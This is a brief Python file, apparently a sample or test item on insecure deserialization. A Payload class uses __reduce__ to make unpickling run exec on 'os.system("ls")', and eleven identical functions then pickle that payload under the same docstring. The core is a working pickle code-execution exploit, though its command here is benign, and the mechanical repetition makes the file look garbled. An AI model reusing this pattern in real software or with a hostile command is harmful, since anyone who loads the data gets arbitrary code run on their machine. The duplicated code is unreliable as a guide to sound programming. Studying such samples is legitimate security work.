import pickle


class Payload(object):
    def __reduce__(self):
        return exec, ('import os;os.system("ls")',)


def makePickleData(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData2(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData3(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData4(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData5(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData6(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData7(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData8(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData9(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData10(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)

def makePickleData11(payload: Payload):
    '''
    Get serialized data from the payload object and serialize it before returning it
    '''
    return pickle.dumps(payload)
